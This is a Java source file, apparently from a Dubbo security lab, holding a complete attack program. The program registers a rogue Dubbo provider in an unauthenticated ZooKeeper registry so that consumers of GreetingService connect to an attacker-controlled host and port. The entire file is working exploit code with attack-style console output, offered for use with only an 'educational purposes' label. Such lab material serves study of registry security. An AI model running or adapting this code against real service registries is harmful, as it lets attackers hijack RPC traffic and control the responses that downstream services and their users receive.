package org.dubbo.sec.lab.registry.zk;

import org.dubbo.sec.lab.common.registry.ZKHelper;
import java.util.List;

/**
 * Registers a rogue Dubbo provider in ZooKeeper without authentication.
 * When consumers query ZK, they receive the attacker's provider URL and connect to it.
 * EDUCATIONAL PURPOSES ONLY.
 */
public class RogueProviderRegister {
    public static void main(String[] args) throws Exception {
        String zkAddr = args.length > 0 ? args[0] : "localhost:2181";
        String attackerHost = args.length > 1 ? args[1] : "192.168.1.100";
        int attackerPort = args.length > 2 ? Integer.parseInt(args[2]) : 9999;

        System.out.println("=== Rogue Provider Registration Attack ===");
        System.out.println("[*] ZooKeeper: " + zkAddr);
        System.out.println("[*] Attacker host: " + attackerHost + ":" + attackerPort);

        ZKHelper zk = new ZKHelper(zkAddr);
        zk.connect();

        String service = "org.dubbo.sec.lab.common.api.GreetingService";
        List<String> existing = zk.discoverProviders(service);
        System.out.println("[*] Existing providers: " + existing.size());
        for (String p : existing) {
            System.out.println("    " + p);
        }

        // Register rogue provider URL
        String rogueUrl = "dubbo://" + attackerHost + ":" + attackerPort
            + "/" + service
            + "?application=rogue-provider"
            + "&dubbo=2.7.8"
            + "&interface=" + service
            + "&methods=sayHello"
            + "&side=provider"
            + "&timestamp=" + System.currentTimeMillis();

        System.out.println("\n[*] Registering rogue provider:");
        System.out.println("    " + rogueUrl);

        zk.registerProvider(service, rogueUrl);

        // Verify registration
        List<String> after = zk.discoverProviders(service);
        System.out.println("\n[+] Providers after attack: " + after.size());
        for (String p : after) {
            System.out.println("    " + p);
        }

        zk.close();
        System.out.println("\n[!] Rogue provider registered successfully!");
        System.out.println("[!] Consumers will now discover the attacker's provider.");
        System.out.println("[!] When they invoke it, the attacker controls the response.");
    }
}
